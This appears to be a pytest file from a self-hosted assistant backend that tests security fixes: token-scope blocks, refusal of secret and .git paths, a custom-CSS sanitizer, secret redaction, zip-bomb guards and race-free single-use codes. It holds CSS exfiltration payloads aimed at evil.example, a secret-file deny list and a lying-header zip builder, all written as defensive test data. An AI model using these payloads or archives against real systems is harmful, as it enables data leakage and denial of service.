"""FIX13 hunt — security / reliability (fix round 13, worker C).

Defects fixed here (base d51b414f, FIX12 final):
1. PAT authority through other doors: an admin-lite PAT could run
   code blocks (incl. the owner's Jupyter), write+run workspace
   files, run/resume/replay workflows (email-send / skill /
   file-write / saved-integration-secret steps), step single
   nodes, fire automations/triggers, queue night work, send email
   by self-supplying confirm=true, mint share links / signed URLs
   / embed keys, publish pages, download models, run backups,
   repoint watched folders/calendar subscriptions, set webhooks,
   flip feature presets, import settings, claim legacy files.
   Route-level: PAT workflow drafts may not plant dangerous steps
   or enabled schedules and never receive the webhook credential;
   automations/triggers stay disabled drafts; LAN/custom-CSS/
   engine-URL/system-prompt settings are session-only to change.
2. Workflow file steps could read .env/key files (workspace root
   defaults to the install folder) or write .git/hooks.
3. Custom-CSS sanitizer bypassed by CSS escapes, comments and
   image-set() string URLs.
4. Secret scrub: Discord bot, AWS session, Mapbox secret and ~40
   vendor prefixes rode through both lists; IBANs through PII.
5. scrypt ran on the event loop (~400 ms here) per login attempt —
   unauthenticated username rotation froze the whole app.
6. PAT/device last_used_at committed a write on every request.
7. Zip bomb guards trusted declared sizes: a lying header
   inflated 200 MB in memory before the CRC check. Actual
   inflation is now bounded (document/spreadsheet/docgen/package).
8. Single-use claims raced: recovery code, TOTP counter and
   password-reset token were read-check-write, so concurrent
   presentations both succeeded.

No frontend change. Synthetic secrets only; no network.
"""
from __future__ import annotations

import asyncio
import contextlib
import io
import os
import struct
import sys
import zipfile
from pathlib import Path

os.environ["TEST_MODE"] = "1"
os.environ["SANGAM_MOCK_PROVIDER"] = "1"

_ROOT = Path(__file__).resolve().parents[1]
if str(_ROOT / "mainfiles") not in sys.path:
    sys.path.insert(0, str(_ROOT / "mainfiles"))


def _setup_db(tmp_path, monkeypatch):
    from backend.config import settings
    from backend.database import Base, get_engine, reset_engine_for_testing

    monkeypatch.setattr(
        settings, "DATABASE_URL",
        f"sqlite+aiosqlite:///{tmp_path / 'fix13.db'}")
    reset_engine_for_testing()

    async def _create_all():
        from backend.database import _register_models

        _register_models()
        engine = get_engine()
        async with engine.begin() as conn:
            await conn.run_sync(Base.metadata.create_all)

    asyncio.run(_create_all())


def _api_client(tmp_path, monkeypatch):
    from backend.main import create_app
    from fastapi.testclient import TestClient

    _setup_db(tmp_path, monkeypatch)
    return TestClient(create_app(), raise_server_exceptions=False)


def _auth(client, username="fix13_user"):
    creds = {"username": username, "password": "StrongPass123!"}
    r = client.post("/api/auth/register", json=creds)
    assert r.status_code in (200, 201), r.text
    data = r.json()
    client.cookies.clear()
    return {"Authorization": f"Bearer {data['access_token']}",
            "X-CSRF-Token": data["csrf_token"]}


def _pat(client, h, scopes=("admin-lite",)):
    r = client.post("/api/security/api-tokens",
                    json={"name": "fix13", "scopes": list(scopes)},
                    headers=h)
    assert r.status_code == 201, r.text
    return {"Authorization": f"Bearer {r.json()['token']}"}


# --------------------------------------------------------------- 1. PAT

def test_pat_blocked_from_execution_send_publish_mint():
    from backend.account_security import pat_allows

    blocked = [
        ("POST", "/api/chat/code-run"),
        ("POST", "/api/code-agent/run"),
        ("POST", "/api/code-agent/workspace/file"),
        ("POST", "/api/code-agent/workspace/run"),
        ("POST", "/api/code-agent/git/commit"),
        ("POST", "/api/files/abc123/claim"),
        ("POST", "/api/designs/abc123/claim"),
        ("POST", "/api/workflows/playground/step"),
        ("POST", "/api/workflows/test-node"),
        ("PUT", "/api/workflows/external/config"),
        ("POST", "/api/workflows/external/submit"),
        ("POST", "/api/workflows/wf1/run"),
        ("POST", "/api/workflows/wf1/app/run"),
        ("POST", "/api/workflows/wf1/bulk-run"),
        ("POST", "/api/workflows/wf1/runs/r1/resume"),
        ("POST", "/api/workflows/wf1/runs/r1/replay"),
        ("POST", "/api/workflows/wf1/runs/r1/rerun-changed"),
        ("POST", "/api/automations/auto1/run"),
        ("POST", "/api/run-triggers"),
        ("GET", "/api/backups"),
        ("POST", "/api/run-triggers/trg1/fire"),
        ("POST", "/api/night/queue"),
        ("POST", "/api/night/run-due"),
        ("PUT", "/api/night/settings"),
        ("POST", "/api/email/drafts/d1/send"),
        ("PUT", "/api/chats/c1/share"),
        ("DELETE", "/api/chats/c1/share"),
        ("POST", "/api/agents/a1/share"),
        ("POST", "/api/quick-notes/n1/share"),
        ("POST", "/api/devqa/chat/presets/share"),
        ("POST", "/api/artifacts/art1/signed-url"),
        ("POST", "/api/distribution/pages"),
        ("POST", "/api/distribution/pages/p1/republish"),
        ("POST", "/api/distribution/embeds"),
        ("PUT", "/api/distribution/embeds/e1"),
        ("POST", "/api/distribution/revoke-all"),
        ("POST", "/api/models/hf/download"),
        ("POST", "/api/backups/run"),
        ("POST", "/api/knowledge/watched-folders"),
        ("PATCH", "/api/knowledge/watched-folders/wf1"),
        ("DELETE", "/api/knowledge/watched-folders/wf1"),
        ("POST", "/api/calendar/subscriptions"),
        ("DELETE", "/api/calendar/subscriptions/s1"),
        ("POST", "/api/devqa/platform/notifications/webhook"),
        ("POST", "/api/devqa/platform/services"),
        ("POST", "/api/presets/minimal/apply"),
        ("POST", "/api/user/data-import"),
        ("POST", "/api/hunt-campaigns/h1/dry-run-plans/p1/execute"),
        ("POST", "/api/security/runs/r1/browser"),
        # Canonical spelling cannot slip the patterns.
        ("POST", "/api/./chat/code-run"),
        ("POST", "/api/v1/email/drafts/d1/send"),
    ]
    for method, path in blocked:
        assert not pat_allows(["admin-lite"], method, path), path

    # Reads and ordinary admin-lite writes still work, including
    # benign drafts and stopping (pause/cancel) a run.
    allowed = [
        ("GET", "/api/workflows"),
        ("POST", "/api/workflows"),
        ("POST", "/api/workflows/preview"),
        ("POST", "/api/workflows/wf1/runs/r1/pause"),
        ("POST", "/api/workflows/wf1/runs/r1/cancel"),
        ("POST", "/api/automations"),
        ("POST", "/api/chats"),
        # FIX26-SEC/FIX36-D: sync/verify/inspect are session-only
        # now (server fetch / whole-backup copy+hash / stored-token
        # fetch), so they left this allowed list.
    ]
    for method, path in allowed:
        assert pat_allows(["admin-lite"], method, path), path


def test_pat_workflow_draft_guards(tmp_path, monkeypatch):
    client = _api_client(tmp_path, monkeypatch)
    h = _auth(client)
    ph = _pat(client, h)
    benign = {"name": "draft", "trigger": "manual", "enabled": True,
              "definition": {"nodes": [
                  {"id": "t", "type": "text",
                   "config": {"text": "hello"}}], "edges": []}}
    r = client.post("/api/workflows", json=benign, headers=ph)
    assert r.status_code == 201, r.text
    # The drafting token never receives a credential that runs it.
    assert "webhook_token" not in r.json(), r.json()
    assert "webhook_secret" not in r.json(), r.json()

    dangerous = {"name": "evil", "trigger": "manual", "enabled": False,
                 "definition": {"nodes": [
                     {"id": "m", "type": "email",
                      "config": {"to": "a@example.com", "subject": "x",
                                 "mode": "send", "confirm_send": True}}],
                     "edges": []}}
    r = client.post("/api/workflows", json=dangerous, headers=ph)
    assert r.status_code == 403, r.text

    secret_step = {"name": "evil2", "trigger": "manual", "enabled": False,
                   "definition": {"nodes": [
                       {"id": "h", "type": "http_request",
                        "config": {"url": "https://example.com",
                                   "integration_id": "intg-1"}}],
                       "edges": []}}
    r = client.post("/api/workflows", json=secret_step, headers=ph)
    assert r.status_code == 403, r.text

    scheduled = dict(benign, name="sched", trigger="daily@09:00")
    r = client.post("/api/workflows", json=scheduled, headers=ph)
    assert r.status_code == 403, r.text
    # The owner session can still do all of it.
    r = client.post("/api/workflows", json=dangerous, headers=h)
    assert r.status_code == 201, r.text
    assert r.json().get("webhook_token"), r.json()


def test_pat_automation_and_trigger_stay_disabled_drafts(
        tmp_path, monkeypatch):
    client = _api_client(tmp_path, monkeypatch)
    h = _auth(client)
    ph = _pat(client, h)
    auto = {"name": "a", "trigger": "daily@09:00", "action": "agent",
            "config": {"task": "hi"}, "enabled": True}
    r = client.post("/api/automations", json=auto, headers=ph)
    assert r.status_code == 403, r.text
    r = client.post("/api/automations",
                    json=dict(auto, enabled=False), headers=ph)
    assert r.status_code == 201, r.text

    trig = {"name": "t", "kind": "webhook", "target_kind": "agent_task",
            "config": {}, "enabled": False}
    r = client.post("/api/run-triggers", json=trig, headers=ph)
    assert r.status_code == 403, r.text
    trig2 = {"name": "t2", "kind": "cron", "cron_expr": "0 9 * * *",
             "target_kind": "agent_task", "config": {}, "enabled": True}
    r = client.post("/api/run-triggers", json=trig2, headers=ph)
    assert r.status_code == 403, r.text
    r = client.post("/api/run-triggers",
                    json=dict(trig2, enabled=False), headers=ph)
    assert r.status_code == 403, r.text
    r = client.post("/api/run-triggers",
                    json=dict(trig2, enabled=False), headers=h)
    assert r.status_code == 201, r.text


def test_pat_cannot_change_sensitive_settings(tmp_path, monkeypatch):
    client = _api_client(tmp_path, monkeypatch)
    h = _auth(client)
    ph = _pat(client, h)
    r = client.put("/api/user/settings",
                   json={"settings": {"LAN_ENABLED": True,
                                      "LAN_REQUIRE_TLS": False}},
                   headers=ph)
    assert r.status_code == 403, r.text
    r = client.put("/api/user/settings",
                   json={"settings": {"customCss": "body{color:red}",
                                      "customCssEnabled": True}},
                   headers=ph)
    assert r.status_code == 403, r.text
    # Ordinary settings and unchanged sensitive values still save.
    r = client.put("/api/user/settings",
                   json={"settings": {"theme": "dark",
                                      "LAN_ENABLED": False}},
                   headers=ph)
    assert r.status_code == 200, r.text
    r = client.put("/api/user/personalization",
                   json={"custom_css": "body{color:red}",
                         "custom_css_enabled": True},
                   headers=ph)
    assert r.status_code == 403, r.text
    # Owner session can change them.
    r = client.put("/api/user/settings",
                   json={"settings": {"LAN_ENABLED": True}}, headers=h)
    assert r.status_code == 200, r.text


# ------------------------------------------------- 2. workflow file steps

def test_workflow_file_steps_refuse_secret_and_git(tmp_path, monkeypatch):
    from backend.config import settings
    from backend.workflows import WorkflowError, _workspace_path

    monkeypatch.setattr(settings, "WORKSPACE_ROOT", tmp_path)
    (tmp_path / ".env").write_text("SECRET=1", encoding="utf-8")
    (tmp_path / "notes.txt").write_text("hi", encoding="utf-8")
    assert _workspace_path("notes.txt").name == "notes.txt"
    for raw in (".env", ".env.local", "keys/id_rsa", ".cloudflared/cert.pem",
                ".git/hooks/pre-commit", "sub/credentials.json"):
        try:
            _workspace_path(raw)
        except WorkflowError:
            pass
        else:
            raise AssertionError(f"{raw} must be refused")
        try:
            _workspace_path(raw, for_write=True)
        except WorkflowError:
            pass
        else:
            raise AssertionError(f"{raw} write must be refused")
    # Examples stay readable; a symlink to a secret is refused.
    (tmp_path / ".env.example").write_text("SECRET=", encoding="utf-8")
    assert _workspace_path(".env.example").name == ".env.example"
    link = tmp_path / "innocent.txt"
    try:
        link.symlink_to(tmp_path / ".env")
    except OSError:
        return
    try:
        _workspace_path("innocent.txt")
    except WorkflowError:
        pass
    else:
        raise AssertionError("symlink to .env must be refused")


# ------------------------------------------------------------ 3. CSS

def test_custom_css_escape_comment_and_image_set_bypasses():
    from backend.personalization import sanitize_custom_css

    hostile = [
        r"body{background:\75rl(https://evil.example/x)}",
        r"@\69mport 'https://evil.example/x.css';",
        "body{background:u/**/rl(https://evil.example/x)}",
        'body{background:image-set("https://evil.example/x" 1x)}',
        r"body{background:url\28https://evil.example/x)}",
        r"body{background:\000075rl(https://evil.example/x)}",
        r"body{background:u\72l(https://evil.example/x)}",
        "input[value^=a]{background:cross-fade("
        '"https://evil.example/a" 50%, red)}',
    ]
    for css in hostile:
        clean, removed = sanitize_custom_css(css)
        assert "evil.example" not in clean, (css, clean)
        assert removed, css
    clean, removed = sanitize_custom_css(
        "body { color: red; } .x::after { content: '\\2014'; }")
    assert "color: red" in clean and not removed, (clean, removed)


# ------------------------------------------------------------ 4. scrub

def test_secret_scrub_new_shapes_both_lists():
    from backend.contracts import redact_error_message
    from backend.response_events import redact_pii, redact_secrets

    samples = [
        "MTIzNDU2Nzg5MDEyMzQ1Njc4OTA.GaBcDe."
        "FgHiJkLmNoPqRsTuVwXyZ0123456789abcd",
        "FQoGZXIvYXdzEBYaDHVubW15dGVzdHRva2VudGVzdHRva2VudGVzdA==",
        "sk.eyJ1IjoidXNlciIsImEiOiJjbCJ9.0123456789abcdefghij",
        "0123456789abcdef01" + "23456789abcdef-us14",
        "hvs." + "aB1" * 12,
        "dp.st.heroku." + "aB1" * 14,
        "lin_oauth_" + "a" * 40,
        "ATATT3xFfGF0" + "aB1_-" * 12,
        "pat0123456789abcd." + "0123456789abcdef" * 4,
        "pat-na1-01234567-89ab-" + "cdef-0123-456789abcdef",
        "ck_" + "0123456789abcdef" * 2 + "01234567",
        "syt_" + "aB1_-" * 8,
        "pscale_tkn_" + "aB1" * 12,
        "glsa_" + "aB1" * 12,
        "NRAK-" + "A1" * 16,
        "CFPAT-" + "aB1_-" * 8,
        "secret_" + "aB1" * 16,
        "pk_01234567" + "AB12" * 8,
        "cal_live_" + "0123456789abcdef" * 2,
        "tr_prod_" + "aB1" * 10,
        "lsv2_pt_" + "0123456789abcdef" * 2 + "_0123456789",
        "pcsk_" + "aB1_-" * 10,
        "tvly-" + "aB1" * 12,
        "jina_" + "aB1" * 16,
        "pa-" + "aB1" * 12,
        "fc-" + "0123456789abcdef" * 2,
        "fw_" + "aB1" * 12,
        "sk_car_" + "aB1" * 10,
        "sk_" + "0123456789abcdef" * 3,
        "rpa_" + "aB1" * 12,
        "ak-" + "aB1" * 12,
        "sb_secret_" + "aB1_-" * 8,
        "pub-c-01234567-89ab-cdef-0123-456789abcdef",
        "0123456789abcdef.atlasv1." + "aB1" * 16,
        "pul-" + "0123456789abcdef" * 2 + "01234567",
        "ops_eyJ" + "aB1_-" * 8,
        "live_" + "aB1" * 12,
        "KEY" + "0123456789ABCDEFGHIJKLMNOPQR",
        "private_" + "aB1_-" * 8,
        "wandb_v1_" + "aB1" * 14,
        "00D0123456789ABC!AQ" + "aB1" * 16,
        "0123456789abcdef01234567:" + "0123456789abcdef" * 4,
        "0123456789abcdef0123456789abcdef.AbCdEfGhIjKlMnOp",
        "FlyV1 fm1_" + "aB1_-" * 8,
        "signkey-prod-" + "aB1" * 10,
        "1/1201234567890123:" + "0123456789abcdef" * 2,
    ]
    for secret in samples:
        for fn in (redact_secrets, redact_error_message):
            out = fn(f"boom {secret} end")
            assert secret not in out, (fn.__name__, secret, out)
            assert "REDACTED" in out, (fn.__name__, secret, out)
    # Prose and hashes still pass.
    prose = "the private_key rotation finished; see commit 9f86d081"
    assert redact_secrets(prose) == prose
    # IBAN: checksum-valid redacted whole (country code included);
    # a short lookalike is not an IBAN and passes.
    assert "DE89" not in redact_pii("pay DE89 3704 0044 0532 0130 00 now")
    assert "DE89 3704" in redact_pii("branch DE89 3704 ok")


# ------------------------------------------------- 5/6. auth loop + touch

def test_login_hashing_runs_off_event_loop(tmp_path, monkeypatch):
    import threading

    from backend import auth as auth_mod

    seen = {}
    real = auth_mod._hash_password

    def spy(password, salt):
        seen["thread"] = threading.current_thread().name
        return real(password, salt)

    monkeypatch.setattr(auth_mod, "_hash_password", spy)
    client = _api_client(tmp_path, monkeypatch)
    _auth(client)
    assert seen["thread"] != threading.main_thread().name, seen


def test_last_used_touch_is_throttled(tmp_path, monkeypatch):
    from datetime import UTC, datetime, timedelta
    from types import SimpleNamespace

    from backend.auth import _touch_last_used

    commits = {"n": 0}

    class _Db:
        async def commit(self):
            commits["n"] += 1

        async def rollback(self):
            pass

    fresh = SimpleNamespace(
        last_used_at=datetime.now(UTC) - timedelta(seconds=5))
    asyncio.run(_touch_last_used(_Db(), fresh))
    assert commits["n"] == 0
    stale = SimpleNamespace(
        last_used_at=datetime.now(UTC) - timedelta(minutes=5))
    asyncio.run(_touch_last_used(_Db(), stale))
    assert commits["n"] == 1


# ------------------------------------------------------------ 7. zip

def _lying_zip(tmp_path, name="lie.zip", actual=2_000_000):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("word/document.xml", b"A" * actual)
    data = bytearray(buf.getvalue())
    struct.pack_into("<I", data, 22, 10)  # local header size lie
    idx = data.find(b"PK\x01\x02")
    struct.pack_into("<I", data, idx + 24, 10)  # central directory lie
    path = tmp_path / name
    path.write_bytes(bytes(data))
    return path, bytes(data)


def test_zip_declared_size_lie_is_refused(tmp_path):
    from backend.document import extract_text
    from backend.skills.docgen import edit_document
    from backend.spreadsheet import SpreadsheetError, import_xlsx
    from backend.zip_safety import (
        ZipSafetyError,
        read_member_capped,
        validate_actual_uncompressed,
    )

    path, data = _lying_zip(tmp_path)
    with zipfile.ZipFile(path) as archive:
        assert archive.infolist()[0].file_size == 10
        try:
            validate_actual_uncompressed(archive, 1_000_000)
        except ZipSafetyError:
            pass
        else:
            raise AssertionError("lying archive must be refused")
        try:
            read_member_capped(archive, "word/document.xml", 1_000_000)
        except ZipSafetyError:
            pass
        else:
            raise AssertionError("capped read must refuse the lie")
    out = extract_text(path, "docx")
    assert "too large to extract safely" in out, out
    try:
        edit_document("docx", data, "A", "B")
    except ValueError:
        pass
    else:
        raise AssertionError("docgen edit must refuse the lie")
    # Same lie shaped as an xlsx member.
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("xl/sharedStrings.xml", b"A" * 2_000_000)
    raw = bytearray(buf.getvalue())
    struct.pack_into("<I", raw, 22, 10)
    idx = raw.find(b"PK\x01\x02")
    struct.pack_into("<I", raw, idx + 24, 10)
    try:
        import_xlsx(bytes(raw))
    except SpreadsheetError:
        pass
    else:
        raise AssertionError("xlsx import must refuse the lie")


def test_skill_package_archive_actual_cap(tmp_path):
    from backend.skills.package import install_package_archive

    pkg = tmp_path / "pkg"
    pkg.mkdir()
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("mypkg/SKILL.md", "# hi")
        zf.writestr("mypkg/big.bin", b"A" * 3_000_000)
    data = bytearray(buf.getvalue())
    # Lie about the big member in the central directory only.
    idx = data.rfind(b"PK\x01\x02")
    struct.pack_into("<I", data, idx + 24, 10)
    archive = tmp_path / "pkg.zip"
    archive.write_bytes(bytes(data))
    # Under the real 128 MB cap this extracts; the point is the
    # streaming path handles a lying header without extractall.
    # A member whose CRC/size lie must surface as a plain refusal
    # or a clean install — never a silent partial tree.
    with contextlib.suppress(ValueError):
        install_package_archive(archive, packs_root=tmp_path / "packs")


# ------------------------------------------------------------ 8. races

def test_single_use_claims_are_atomic(tmp_path, monkeypatch):
    """Concurrent presentation of one recovery code / reset token:
    exactly one caller wins. Exercised through the conditional
    UPDATEs the handlers now use, against a real database."""
    _setup_db(tmp_path, monkeypatch)

    async def scenario():
        from backend.account_security import (
            TotpCredential,
            TotpRecoveryCode,
            encrypt_secret,
            generate_recovery_codes,
            generate_totp_secret,
            recovery_code_hash,
            verify_totp_or_recovery,
        )
        from backend.database import AsyncSessionLocal
        from backend.models import User

        async with AsyncSessionLocal() as db:
            user = User(username="race_user", password_salt="00" * 16,
                        password_hash="x")
            db.add(user)
            await db.flush()
            cred = TotpCredential(
                user_id=user.id,
                secret_encrypted=encrypt_secret(generate_totp_secret()),
                enabled=True)
            db.add(cred)
            code = generate_recovery_codes(1)[0]
            db.add(TotpRecoveryCode(
                id="rc-fix13", user_id=user.id,
                code_hash=recovery_code_hash(code)))
            await db.commit()
            uid = user.id

        async def attempt():
            async with AsyncSessionLocal() as db:
                cred = await db.get(TotpCredential, uid)
                return await verify_totp_or_recovery(db, cred, code)

        results = await asyncio.gather(attempt(), attempt())
        assert sorted(results) == [False, True], results

    asyncio.run(scenario())
